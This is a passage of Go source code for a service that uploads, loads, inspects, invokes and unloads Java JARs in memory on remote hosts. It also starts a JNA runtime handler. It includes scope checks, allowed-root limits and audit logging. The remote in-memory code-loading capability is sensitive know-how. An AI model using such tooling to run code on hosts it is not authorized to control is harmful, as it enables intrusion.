		}

		switch action {
		case "assemble_begin":
			if in.TotalBytes <= 0 {
				ierr := &javaexec.Error{Code: "invalid_argument", Message: "total_bytes must be positive"}
				logUploadFail(action, ierr)
				return nil, ierr
			}
			if in.TotalBytes > javaexec.MaxJARMemoryBytes {
				perr := &javaexec.Error{Code: "payload_too_large", Message: fmt.Sprintf("total_bytes %d exceeds limit of %d bytes", in.TotalBytes, javaexec.MaxJARMemoryBytes)}
				logUploadFail(action, perr)
				return nil, perr
			}
			if !isValidOptionalSHA256Hex(in.SHA256) {
				serr := &javaexec.Error{Code: "invalid_argument", Message: "sha256 must be a 64-character hex digest"}
				logUploadFail(action, serr)
				return nil, serr
			}
			now := time.Now()
			s.mu.Lock()
			cur := s.ensureCachedPluginClientLocked(site, kh)
			prunePendingJarUploadsLocked(cur, now)
			activeCount := len(cur.pendingJarUploads)
			s.mu.Unlock()
			if activeCount >= maxPendingJarUploadsPerSite {
				qerr := &javaexec.Error{Code: "too_many_uploads", Message: fmt.Sprintf("too many active JAR upload sessions (max %d)", maxPendingJarUploadsPerSite)}
				logUploadFail(action, qerr)
				return nil, qerr
			}

			hostArgs := map[string]any{
				"action":      []byte("assemble_begin"),
				"purpose":     []byte("jar"),
				"total_bytes": []byte(strconv.Itoa(in.TotalBytes)),
			}
			if strings.TrimSpace(in.SHA256) != "" {
				hostArgs["sha256"] = []byte(strings.ToLower(strings.TrimSpace(in.SHA256)))
			}
			resp, rerr := s.invokeJavaExecHost(reqCtx, site, keys, pc, hostArgs, timeoutMS)
			if rerr != nil {
				logUploadFail(action, rerr)
				return nil, rerr
			}
			m := ntlvStringMap(resp.Data)
			status := "ok"
			errCode, errMsg := "", ""
			if !resp.OK || m["ok"] == "0" {
				status = "error"
				errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "upload_failed")
				errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
			}
			uid := firstNonEmpty(strings.TrimSpace(m["upload_id"]), strings.TrimSpace(in.UploadID))
			if status == "ok" && uid != "" {
				now = time.Now()
				var overQuota bool
				s.mu.Lock()
				cur = s.ensureCachedPluginClientLocked(site, kh)
				prunePendingJarUploadsLocked(cur, now)
				if _, exists := cur.pendingJarUploads[uid]; !exists && len(cur.pendingJarUploads) >= maxPendingJarUploadsPerSite {
					overQuota = true
				} else {
					cur.pendingJarUploads[uid] = &pendingJarUploadSession{
						buf:         make([]byte, 0, min(in.TotalBytes, 65536)),
						totalBytes:  in.TotalBytes,
						expectedSHA: strings.ToLower(strings.TrimSpace(in.SHA256)),
						createdAt:   now,
						expiresAt:   now.Add(pendingJarUploadTTL),
					}
				}
				s.mu.Unlock()
				if overQuota {
					s.abortHostUpload(reqCtx, site, keys, pc, uid)
					qerr := &javaexec.Error{Code: "too_many_uploads", Message: fmt.Sprintf("too many active JAR upload sessions (max %d)", maxPendingJarUploadsPerSite)}
					logUploadFail(uid, qerr)
					return nil, qerr
				}
			}
			targetSummary := firstNonEmpty(uid, action)
			env := &JavaExecEnvelope{
				Panel:         javaexec.PanelJAR,
				Action:        action,
				Source:        source,
				PluginID:      javaexec.JARPluginID,
				LayerID:       javaexec.HostPluginID,
				PluginVer:     javaexec.JARPluginVer,
				RunID:         trace.runID,
				HostID:        m["host_id"],
				Status:        status,
				TargetSummary: targetSummary,
				CacheHit:      resp.CacheHit,
				DurationMS:    resp.DurationMS,
				ErrorCode:     errCode,
				ErrorMessage:  errMsg,
				Data:          resp.Data,
				Logs:          trace.logs(),
			}
			s.persistJavaExecHistory(site.ID, env, reqMeta)
			s.logActivityWithDetails(ctx, actor, actName, site.ID, targetSummary, "allow", firstNonEmpty(errCode, "ok"), &store.ActivityDetails{
				Summary:   "JAR upload session started: " + targetSummary,
				Params:    reqMeta,
				AuthScope: authScope,
				Result:    map[string]any{"status": status, "upload_id": uid, "error_code": errCode},
				HighRisk:  true,
			})
			return env, nil

		case "assemble_append":
			uid := strings.TrimSpace(in.UploadID)
			if uid == "" {
				ierr := &javaexec.Error{Code: "invalid_argument", Message: "upload_id is required"}
				logUploadFail(action, ierr)
				return nil, ierr
			}
			chunk, derr := decodeJARUploadChunk(in.ChunkB64)
			if derr != nil {
				logUploadFail(uid, derr)
				return nil, derr
			}
			now := time.Now()
			s.mu.Lock()
			cur := s.ensureCachedPluginClientLocked(site, kh)
			prunePendingJarUploadsLocked(cur, now)
			sess := cur.pendingJarUploads[uid]
			s.mu.Unlock()
			if sess == nil {
				herr := &javaexec.Error{Code: "handle_not_found", Message: "upload session not found or expired: " + uid}
				logUploadFail(uid, herr)
				return nil, herr
			}

			sess.mu.Lock()
			defer sess.mu.Unlock()

			now = time.Now()
			s.mu.Lock()
			expiredOrClosed := sess.closed || !now.Before(sess.expiresAt)
			if expiredOrClosed {
				sess.closed = true
				if c := s.pluginClients[site.ID]; c != nil && c.pendingJarUploads[uid] == sess {
					delete(c.pendingJarUploads, uid)
				}
			}
			s.mu.Unlock()
			if expiredOrClosed {
				herr := &javaexec.Error{Code: "handle_not_found", Message: "upload session expired or closed: " + uid}
				logUploadFail(uid, herr)
				return nil, herr
			}
			if len(sess.buf)+len(chunk) > sess.totalBytes {
				perr := &javaexec.Error{
					Code:    "payload_too_large",
					Message: fmt.Sprintf("appended bytes (%d) exceed declared total_bytes (%d)", len(sess.buf)+len(chunk), sess.totalBytes),
				}
				logUploadFail(uid, perr)
				return nil, perr
			}

			resp, rerr := s.invokeJavaExecHost(reqCtx, site, keys, pc, map[string]any{
				"action":    []byte("assemble_append"),
				"upload_id": []byte(uid),
				"chunk":     chunk,
			}, timeoutMS)
			if rerr != nil {
				logUploadFail(uid, rerr)
				return nil, rerr
			}
			m := ntlvStringMap(resp.Data)
			status := "ok"
			errCode, errMsg := "", ""
			if !resp.OK || m["ok"] == "0" {
				status = "error"
				errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "upload_failed")
				errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
			}
			if status == "ok" {
				s.mu.Lock()
				if !sess.closed {
					if c := s.pluginClients[site.ID]; c != nil && c.pendingJarUploads[uid] == sess {
						sess.buf = append(sess.buf, chunk...)
						sess.expiresAt = time.Now().Add(pendingJarUploadTTL)
					}
				}
				s.mu.Unlock()
				trace.add("artifact", "info", "Appended JAR upload chunk", map[string]any{"upload_id": uid, "chunk_bytes": len(chunk)})
			} else if errCode == "handle_not_found" || errCode == "upload_expired" {
				sess.buf = nil
				s.mu.Lock()
				sess.closed = true
				if c := s.pluginClients[site.ID]; c != nil && c.pendingJarUploads[uid] == sess {
					delete(c.pendingJarUploads, uid)
				}
				s.mu.Unlock()
			}
			env := &JavaExecEnvelope{
				Panel:         javaexec.PanelJAR,
				Action:        action,
				Source:        source,
				PluginID:      javaexec.JARPluginID,
				LayerID:       javaexec.HostPluginID,
				PluginVer:     javaexec.JARPluginVer,
				RunID:         trace.runID,
				HostID:        m["host_id"],
				Status:        status,
				TargetSummary: uid,
				CacheHit:      resp.CacheHit,
				DurationMS:    resp.DurationMS,
				ErrorCode:     errCode,
				ErrorMessage:  errMsg,
				Data:          resp.Data,
				Logs:          trace.logs(),
			}
			if status == "error" {
				s.persistJavaExecHistory(site.ID, env, reqMeta)
				s.logActivityWithDetails(ctx, actor, actName, site.ID, uid, "allow", errCode, &store.ActivityDetails{
					Summary:   "JAR upload chunk append failed: " + uid,
					Params:    reqMeta,
					AuthScope: authScope,
					Result:    map[string]any{"status": status, "upload_id": uid, "error_code": errCode, "error_message": errMsg},
					HighRisk:  true,
				})
			}
			return env, nil

		default: // assemble_abort
			uid := strings.TrimSpace(in.UploadID)
			s.mu.Lock()
			cur := s.ensureCachedPluginClientLocked(site, kh)
			prunePendingJarUploadsLocked(cur, time.Now())
			sess := cur.pendingJarUploads[uid]
			if sess != nil {
				sess.closed = true
				delete(cur.pendingJarUploads, uid)
			}
			s.mu.Unlock()
			if sess != nil {
				sess.mu.Lock()
				sess.buf = nil
				sess.mu.Unlock()
			}
			resp, rerr := s.invokeJavaExecHost(reqCtx, site, keys, pc, map[string]any{
				"action":    []byte("assemble_abort"),
				"upload_id": []byte(uid),
			}, timeoutMS)
			if rerr != nil {
				logUploadFail(firstNonEmpty(uid, action), rerr)
				return nil, rerr
			}
			m := ntlvStringMap(resp.Data)
			status := "ok"
			errCode, errMsg := "", ""
			if !resp.OK || m["ok"] == "0" {
				status = "error"
				errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "upload_failed")
				errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
			}
			targetSummary := firstNonEmpty(uid, action)
			env := &JavaExecEnvelope{
				Panel:         javaexec.PanelJAR,
				Action:        action,
				Source:        source,
				PluginID:      javaexec.JARPluginID,
				LayerID:       javaexec.HostPluginID,
				PluginVer:     javaexec.JARPluginVer,
				RunID:         trace.runID,
				HostID:        m["host_id"],
				Status:        status,
				TargetSummary: targetSummary,
				CacheHit:      resp.CacheHit,
				DurationMS:    resp.DurationMS,
				ErrorCode:     errCode,
				ErrorMessage:  errMsg,
				Data:          resp.Data,
				Logs:          trace.logs(),
			}
			s.persistJavaExecHistory(site.ID, env, reqMeta)
			s.logActivityWithDetails(ctx, actor, actName, site.ID, targetSummary, "allow", firstNonEmpty(errCode, "ok"), &store.ActivityDetails{
				Summary:   "Aborted JAR upload session " + targetSummary,
				Params:    reqMeta,
				AuthScope: authScope,
				Result:    map[string]any{"status": status, "upload_id": uid, "error_code": errCode},
				HighRisk:  true,
			})
			return env, nil
		}
	}

	parent, err := javaexec.NormalizeJARParentSpec(in.Parent)
	if err != nil {
		return nil, err
	}

	layerArgs := map[string]any{
		"parent_kind": []byte(parent.Kind),
	}
	applyAllowedRootsArg(layerArgs, allowedRoots)
	switch parent.Kind {
	case "jar", "jars":
		if wireRef := parent.WireJarRef(); wireRef != "" {
			layerArgs["parent_jar_id"] = []byte(wireRef)
		}
	case "loader":
		if parent.LoaderID != "" {
			layerArgs["parent_loader_id"] = []byte(parent.LoaderID)
		}
	}
	if strings.TrimSpace(in.Label) != "" {
		layerArgs["label"] = []byte(strings.TrimSpace(in.Label))
	}

	var memRaw []byte
	var autoChunkedUploadID string
	var reqSummary map[string]any
	var targetSummary string
	started := time.Now()

	switch action {
	case "load_disk":
		p := strings.TrimSpace(in.Path)
		if p == "" {
			return nil, &javaexec.Error{Code: "invalid_argument", Message: "path is required for load_disk"}
		}
		layerArgs["action"] = []byte("load_disk")
		layerArgs["path"] = []byte(p)
		targetSummary = p
		reqSummary = map[string]any{"action": "load_disk", "path": p, "parent": parent}
		trace.add("prepare", "info", "Loading JAR from target disk path", reqSummary)
	case "load_memory", "assemble_commit":
		layerArgs["action"] = []byte("load_memory")
		switch {
		case strings.TrimSpace(in.UploadID) != "":
			layerArgs["upload_id"] = []byte(strings.TrimSpace(in.UploadID))
			targetSummary = firstNonEmpty(in.Label, in.UploadID)
			reqSummary = map[string]any{"action": action, "upload_id": in.UploadID, "parent": parent}
		case strings.TrimSpace(in.ArtifactID) != "":
			raw, label, aerr := s.buildInMemoryJARFromArtifact(site.ID, strings.TrimSpace(in.ArtifactID))
			if aerr != nil {
				return nil, aerr
			}
			memRaw = raw
			if strings.TrimSpace(in.Label) == "" {
				layerArgs["label"] = []byte(label)
			}
			targetSummary = firstNonEmpty(in.Label, label)
			reqSummary = map[string]any{"action": "load_memory", "artifact_id": in.ArtifactID, "size_bytes": len(raw), "parent": parent}
		default:
			raw, _, derr := javaexec.DecodeClassBytes(in.JarBytesB64, "", javaexec.MaxJARMemoryBytes)
			if derr != nil {
				return nil, derr
			}
			memRaw = raw
			targetSummary = firstNonEmpty(in.Label, "memory.jar")
			reqSummary = map[string]any{"action": "load_memory", "size_bytes": len(raw), "parent": parent}
		}
		if len(memRaw) > 0 {
			if len(memRaw) > javaexec.MaxJARInlineBytes {
				uid, uerr := s.uploadChunkedToHost(reqCtx, site, keys, pc, "jar", memRaw, timeoutMS)
				if uerr != nil {
					s.logActivityWithDetails(ctx, actor, actName, site.ID, targetSummary, "allow", errorCodeOf(uerr), &store.ActivityDetails{
						Summary:   "JAR chunked upload failed",
						Params:    reqSummary,
						AuthScope: authScope,
						Result:    errorResultDetails(uerr),
						HighRisk:  true,
					})
					return nil, uerr
				}
				autoChunkedUploadID = uid
				layerArgs["upload_id"] = []byte(uid)
				trace.add("artifact", "info", "Chunked memory JAR uploaded to host", map[string]any{"upload_id": uid, "size_bytes": len(memRaw)})
			} else {
				layerArgs["jar_bytes"] = memRaw
			}
		}
		trace.add("dispatch", "info", "Mounting in-memory JAR handle", reqSummary)
	default:
		return nil, &javaexec.Error{Code: "invalid_argument", Message: fmt.Sprintf("unsupported jar load action %q", action)}
	}

	var pendingUploadRaw []byte
	if (action == "load_memory" || action == "assemble_commit") && strings.TrimSpace(in.UploadID) != "" {
		uid := strings.TrimSpace(in.UploadID)
		kh := hex.EncodeToString(keys.Magic[:])
		s.mu.Lock()
		cur := s.ensureCachedPluginClientLocked(site, kh)
		prunePendingJarUploadsLocked(cur, time.Now())
		sess := cur.pendingJarUploads[uid]
		if sess != nil {
			sess.closed = true
			delete(cur.pendingJarUploads, uid)
		}
		s.mu.Unlock()
		if sess != nil {
			sess.mu.Lock()
			if len(sess.buf) > 0 {
				pendingUploadRaw = append([]byte(nil), sess.buf...)
			}
			sess.buf = nil
			sess.mu.Unlock()
		}
	}

	resp, err := s.invokeJavaExecHostLayer(reqCtx, site, keys, pc, javaexec.JARHostLayerID, javaexec.JARPluginVer, layerArgs, timeoutMS)
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, site.ID, targetSummary, "allow", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "JAR load RPC failed",
			Params:    reqSummary,
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	durMS := time.Since(started).Milliseconds()
	m := ntlvStringMap(resp.Data)
	if autoChunkedUploadID != "" {
		if resp.Data == nil {
			resp.Data = make(map[string]any)
		}
		resp.Data["chunked_upload"] = true
		if _, ok := resp.Data["upload_id"]; !ok {
			resp.Data["upload_id"] = autoChunkedUploadID
		}
	}
	status := "ok"
	errCode, errMsg := "", ""
	if !resp.OK || m["ok"] == "0" {
		status = "error"
		errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "jar_load_failed")
		errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
		trace.add("response", "error", "JAR load failed", map[string]any{"error_code": errCode, "error_message": errMsg})
	} else {
		remoteSHA := strings.ToLower(strings.TrimSpace(m["sha256"]))
		switch {
		case len(memRaw) > 0:
			s.rememberLoadedJarBytesWithSource(site, keys, m["jar_id"], memRaw, remoteSHA, memoryJarSentinelPath)
		case len(pendingUploadRaw) > 0 && remoteSHA != "" && javaexec.SHA256Hex(pendingUploadRaw) == remoteSHA:
			s.rememberLoadedJarBytesWithSource(site, keys, m["jar_id"], pendingUploadRaw, remoteSHA, memoryJarSentinelPath)
		case (action == "load_memory" || action == "assemble_commit") && remoteSHA != "":
			s.rememberLoadedJarMeta(site, keys, m["jar_id"], remoteSHA, memoryJarSentinelPath)
		case action == "load_disk" && remoteSHA != "":
			s.rememberLoadedJarMeta(site, keys, m["jar_id"], remoteSHA, firstNonEmpty(strings.TrimSpace(m["path"]), strings.TrimSpace(in.Path)))
		}
		targetSummary = firstNonEmpty(m["jar_id"], targetSummary)
		trace.add("response", "success", "JAR handle mounted on host", map[string]any{"jar_id": m["jar_id"], "class_count": m["class_count"], "multi_release": m["multi_release"]})
	}

	env := &JavaExecEnvelope{
		Panel:         javaexec.PanelJAR,
		Action:        action,
		Source:        source,
		PluginID:      javaexec.JARPluginID,
		LayerID:       javaexec.JARHostLayerID,
		PluginVer:     javaexec.JARPluginVer,
		RunID:         trace.runID,
		HostID:        m["host_id"],
		Status:        status,
		TargetSummary: targetSummary,
		CacheHit:      m["layer_cache_hit"] == "1",
		DurationMS:    durMS,
		ErrorCode:     errCode,
		ErrorMessage:  errMsg,
		Data:          resp.Data,
		Logs:          trace.logs(),
	}
	s.persistJavaExecHistory(site.ID, env, reqSummary)
	s.logActivityWithDetails(ctx, actor, actName, site.ID, targetSummary, decisionForJavaExecCode(errCode), firstNonEmpty(errCode, "ok"), &store.ActivityDetails{
		Summary:   "Loaded JAR " + targetSummary,
		Params:    reqSummary,
		AuthScope: authScope,
		Result:    map[string]any{"status": status, "jar_id": m["jar_id"], "error_code": errCode},
		HighRisk:  true,
	})
	return env, nil
}

func (s *Service) InspectJavaJAR(ctx context.Context, actor Actor, siteID string, in JavaJARInspectInput) (*JavaExecEnvelope, error) {
	action := strings.ToLower(strings.TrimSpace(in.Action))
	if action == "" {
		action = "list_jars"
	}
	actName := "java.code_exec.jar_inspect"
	if actor.Type == "mcp" {
		actName = "mcp.inspect_java_code_exec"
	}
	authScope := s.buildActivityAuthScope(ctx, actor, siteID, ScopeCodeExecRead, nil)
	params := map[string]any{"action": action, "jar_id": in.JarID, "class_name": in.ClassName, "resource_name": in.ResourceName}
	if _, err := s.requireJavaSite(ctx, siteID); err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, in.JarID, "deny", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "JAR inspect rejected",
			Params:    params,
			AuthScope: authScope,
			Result:    errorResultDetails(err),
		})
		return nil, err
	}
	allowedRoots := allowedRootsFromScope(authScope)
	if strings.TrimSpace(in.JarID) != "" && action != "list_jars" {
		if cerr := s.checkCachedDiskJarAllowedRoots(siteID, strings.TrimSpace(in.JarID), allowedRoots); cerr != nil {
			s.logActivityWithDetails(ctx, actor, actName, siteID, strings.TrimSpace(in.JarID), "deny", "path_not_allowed", &store.ActivityDetails{
				Summary:    "JAR inspect denied outside allowed_roots",
				TargetPath: strings.TrimSpace(in.JarID),
				Params:     params,
				AuthScope:  authScope,
				Result:     errorResultDetails(cerr),
			})
			return nil, cerr
		}
	}
	layerArgs := map[string]any{"action": []byte(action)}
	applyAllowedRootsArg(layerArgs, allowedRoots)
	if in.JarID != "" {
		layerArgs["jar_id"] = []byte(strings.TrimSpace(in.JarID))
	}
	if in.Offset > 0 {
		layerArgs["offset"] = []byte(strconv.Itoa(in.Offset))
	}
	if in.Limit > 0 {
		layerArgs["limit"] = []byte(strconv.Itoa(in.Limit))
	}
	if in.Query != "" {
		layerArgs["query"] = []byte(in.Query)
	}
	if in.IncludeResources {
		layerArgs["include_resources"] = []byte("1")
	}
	if in.ClassName != "" {
		layerArgs["class_name"] = []byte(strings.TrimSpace(in.ClassName))
	}
	if in.ResourceName != "" {
		layerArgs["resource_name"] = []byte(strings.TrimSpace(in.ResourceName))
	}
	call, err := s.newRemotePluginClient(ctx, siteID, s.pingTimeout)
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, in.JarID, "deny", errorCodeOf(err), &store.ActivityDetails{Summary: "JAR inspect denied", Params: params, AuthScope: authScope, Result: errorResultDetails(err)})
		return nil, err
	}
	defer call.cancel()
	trace := newPluginRunTrace()
	started := time.Now()
	resp, err := s.invokeJavaExecHostLayer(call.ctx, call.site, call.keys, call.sess, javaexec.JARHostLayerID, javaexec.JARPluginVer, layerArgs, 15000)
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, call.site.ID, in.JarID, "allow", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "JAR inspect RPC failed",
			Params:    params,
			AuthScope: authScope,
			Result:    errorResultDetails(err),
		})
		return nil, err
	}
	m := ntlvStringMap(resp.Data)
	status := "ok"
	errCode, errMsg := "", ""
	if !resp.OK || m["ok"] == "0" {
		status = "error"
		errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "jar_inspect_failed")
		errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
	}
	targetSummary := firstNonEmpty(in.ClassName, in.ResourceName, in.JarID, action)
	env := &JavaExecEnvelope{
		Panel:         javaexec.PanelJAR,
		Action:        action,
		Source:        firstNonEmpty(actorSource(actor, "inspect_java_code_exec"), "java_exec"),
		PluginID:      javaexec.JARPluginID,
		LayerID:       javaexec.JARHostLayerID,
		PluginVer:     javaexec.JARPluginVer,
		RunID:         trace.runID,
		HostID:        m["host_id"],
		Status:        status,
		TargetSummary: targetSummary,
		CacheHit:      m["layer_cache_hit"] == "1",
		DurationMS:    time.Since(started).Milliseconds(),
		ErrorCode:     errCode,
		ErrorMessage:  errMsg,
		Data:          resp.Data,
		Logs:          trace.logs(),
	}
	s.logActivityWithDetails(ctx, actor, actName, call.site.ID, targetSummary, decisionForJavaExecCode(errCode), firstNonEmpty(errCode, "ok"), &store.ActivityDetails{
		Summary:   "Inspected JAR " + targetSummary,
		Params:    params,
		AuthScope: authScope,
		Result:    map[string]any{"status": status, "action": action, "error_code": errCode},
	})
	return env, nil
}

func (s *Service) InvokeJavaJAR(ctx context.Context, actor Actor, siteID string, in JavaJARInvokeInput) (*JavaExecEnvelope, error) {
	action := strings.ToLower(strings.TrimSpace(in.Action))
	if action == "" {
		action = "invoke"
	}
	timeoutMS := in.TimeoutMS
	if timeoutMS == 0 {
		timeoutMS = javaexec.DefaultSnippetTimeoutMS
	}
	if timeoutMS > javaexec.MaxSnippetTimeoutMS {
		timeoutMS = javaexec.MaxSnippetTimeoutMS
	}
	actName := "java.code_exec.jar_invoke"
	if actor.Type == "mcp" {
		actName = "mcp.invoke_java_jar"
	}
	authScope := s.buildActivityAuthScope(ctx, actor, siteID, ScopeCodeExecManage, nil)
	reqSummary := map[string]any{"action": action, "jar_id": in.JarID, "class_name": in.ClassName, "method": in.Method}
	if _, err := s.requireJavaSite(ctx, siteID); err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, in.JarID, "deny", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "JAR invoke rejected",
			Params:    reqSummary,
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	allowedRoots := allowedRootsFromScope(authScope)
	if cerr := s.checkCachedDiskJarAllowedRoots(siteID, strings.TrimSpace(in.JarID), allowedRoots); cerr != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, strings.TrimSpace(in.JarID), "deny", "path_not_allowed", &store.ActivityDetails{
			Summary:    "JAR invoke denied outside allowed_roots",
			TargetPath: strings.TrimSpace(in.JarID),
			Params:     reqSummary,
			AuthScope:  authScope,
			Result:     errorResultDetails(cerr),
			HighRisk:   true,
		})
		return nil, cerr
	}
	trace := newPluginRunTrace()
	layerArgs := map[string]any{
		"action":     []byte(action),
		"jar_id":     []byte(strings.TrimSpace(in.JarID)),
		"timeout_ms": []byte(strconv.FormatUint(uint64(timeoutMS), 10)),
	}
	applyAllowedRootsArg(layerArgs, allowedRoots)
	if in.ClassName != "" {
		layerArgs["class_name"] = []byte(strings.TrimSpace(in.ClassName))
	}
	if in.Method != "" {
		layerArgs["method"] = []byte(strings.TrimSpace(in.Method))
	}
	if len(in.InvokeArgs) > 0 {
		layerArgs["invoke_args"] = append([]string(nil), in.InvokeArgs...)
	} else if in.Args != "" {
		layerArgs["args"] = []byte(in.Args)
	}

	call, err := s.newRemotePluginClient(ctx, siteID, max(s.fileTimeout, time.Duration(timeoutMS)*time.Millisecond+8*time.Second))
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, in.JarID, "deny", errorCodeOf(err), &store.ActivityDetails{Summary: "JAR invoke denied", Params: reqSummary, AuthScope: authScope, Result: errorResultDetails(err), HighRisk: true})
		return nil, err
	}
	defer call.cancel()
	trace.add("dispatch", "info", "Invoking JAR entry", reqSummary)
	started := time.Now()
	resp, err := s.invokeJavaExecHostLayer(call.ctx, call.site, call.keys, call.sess, javaexec.JARHostLayerID, javaexec.JARPluginVer, layerArgs, timeoutMS+4000)
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, call.site.ID, in.JarID, "allow", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "JAR invoke RPC failed",
			Params:    reqSummary,
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	m := ntlvStringMap(resp.Data)
	status := "ok"
	errCode, errMsg := "", ""
	if !resp.OK || m["ok"] == "0" {
		status = "error"
		errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "invocation_failed")
		errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
		trace.add("response", "error", "JAR invocation failed", map[string]any{"error_code": errCode, "error_message": errMsg})
	} else {
		trace.add("response", "success", "JAR invocation completed", map[string]any{"result_type": m["result_type"]})
	}
	target := firstNonEmpty(m["class_name"], in.ClassName, in.JarID)
	if m["method"] != "" {
		target += "#" + m["method"]
	}
	env := &JavaExecEnvelope{
		Panel:         javaexec.PanelJAR,
		Action:        action,
		Source:        actorSource(actor, "invoke_java_jar"),
		PluginID:      javaexec.JARPluginID,
		LayerID:       javaexec.JARHostLayerID,
		PluginVer:     javaexec.JARPluginVer,
		RunID:         trace.runID,
		HostID:        m["host_id"],
		Status:        status,
		TargetSummary: target,
		CacheHit:      m["layer_cache_hit"] == "1",
		DurationMS:    time.Since(started).Milliseconds(),
		Truncated:     m["truncated"] == "1" || m["stack_truncated"] == "1",
		ErrorCode:     errCode,
		ErrorMessage:  errMsg,
		Data:          resp.Data,
		Logs:          trace.logs(),
	}
	s.persistJavaExecHistory(call.site.ID, env, reqSummary)
	s.logActivityWithDetails(ctx, actor, actName, call.site.ID, target, decisionForJavaExecCode(errCode), firstNonEmpty(errCode, "ok"), &store.ActivityDetails{
		Summary: "Invoked JAR " + target, Params: reqSummary, AuthScope: authScope,
		Result: map[string]any{"status": status, "error_code": errCode}, HighRisk: true,
	})
	return env, nil
}

func (s *Service) UnloadJavaJAR(ctx context.Context, actor Actor, siteID string, in JavaJARUnloadInput) (*JavaExecEnvelope, error) {
	actName := "java.code_exec.jar_unload"
	if actor.Type == "mcp" {
		actName = "mcp.unload_java_jar"
	}
	authScope := s.buildActivityAuthScope(ctx, actor, siteID, ScopeCodeExecManage, nil)
	jarID := strings.TrimSpace(in.JarID)
	if _, err := s.requireJavaSite(ctx, siteID); err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, jarID, "deny", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "JAR unload rejected",
			Params:    map[string]any{"jar_id": jarID, "force": in.Force},
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	trace := newPluginRunTrace()
	if jarID == "" {
		return nil, &javaexec.Error{Code: "invalid_argument", Message: "jar_id is required"}
	}
	call, err := s.newRemotePluginClient(ctx, siteID, s.pingTimeout)
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, jarID, "deny", errorCodeOf(err), &store.ActivityDetails{Summary: "JAR unload denied", Params: map[string]any{"jar_id": jarID, "force": in.Force}, AuthScope: authScope, Result: errorResultDetails(err), HighRisk: true})
		return nil, err
	}
	defer call.cancel()
	started := time.Now()
	resp, err := s.invokeJavaExecHostLayer(call.ctx, call.site, call.keys, call.sess, javaexec.JARHostLayerID, javaexec.JARPluginVer, map[string]any{
		"action": []byte("unload"),
		"jar_id": []byte(jarID),
		"force":  []byte(boolFlag(in.Force)),
	}, 15000)
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, call.site.ID, jarID, "allow", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "JAR unload RPC failed",
			Params:    map[string]any{"jar_id": jarID, "force": in.Force},
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	m := ntlvStringMap(resp.Data)
	status := "ok"
	errCode, errMsg := "", ""
	if !resp.OK || m["ok"] == "0" {
		status = "error"
		errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "unload_failed")
		errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
	} else {
		s.forgetLoadedJarBytes(call.site.ID, jarID)
	}
	env := &JavaExecEnvelope{
		Panel:         javaexec.PanelJAR,
		Action:        "unload",
		Source:        actorSource(actor, "unload_java_jar"),
		PluginID:      javaexec.JARPluginID,
		LayerID:       javaexec.JARHostLayerID,
		PluginVer:     javaexec.JARPluginVer,
		RunID:         trace.runID,
		HostID:        m["host_id"],
		Status:        status,
		TargetSummary: jarID,
		DurationMS:    time.Since(started).Milliseconds(),
		ErrorCode:     errCode,
		ErrorMessage:  errMsg,
		Data:          resp.Data,
		Logs:          trace.logs(),
	}
	s.persistJavaExecHistory(call.site.ID, env, map[string]any{"jar_id": jarID, "force": in.Force})
	s.logActivityWithDetails(ctx, actor, actName, call.site.ID, jarID, "allow", firstNonEmpty(errCode, "ok"), &store.ActivityDetails{
		Summary: "Unloaded JAR " + jarID, Params: map[string]any{"jar_id": jarID, "force": in.Force}, AuthScope: authScope,
		Result: map[string]any{"status": status, "error_code": errCode}, HighRisk: true,
	})
	return env, nil
}

// ==================== Phase 3: java.jna & Tools Bridge Service Methods ====================

func (s *Service) ManageJavaJNATool(ctx context.Context, actor Actor, siteID string, in JavaJNARuntimeInput) (*JavaExecEnvelope, error) {
	action := strings.ToLower(strings.TrimSpace(in.Action))
	if action == "" {
		action = "status"
	}
	actName := "java.code_exec.jna_runtime"
	if actor.Type == "mcp" {
		actName = "mcp.manage_java_jna_tool"
	}
	authScope := s.buildActivityAuthScope(ctx, actor, siteID, ScopeCodeExecManage, nil)
	if _, err := s.requireJavaSite(ctx, siteID); err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, action, "deny", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "JNA runtime action rejected",
			Params:    map[string]any{"action": action},
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	trace := newPluginRunTrace()
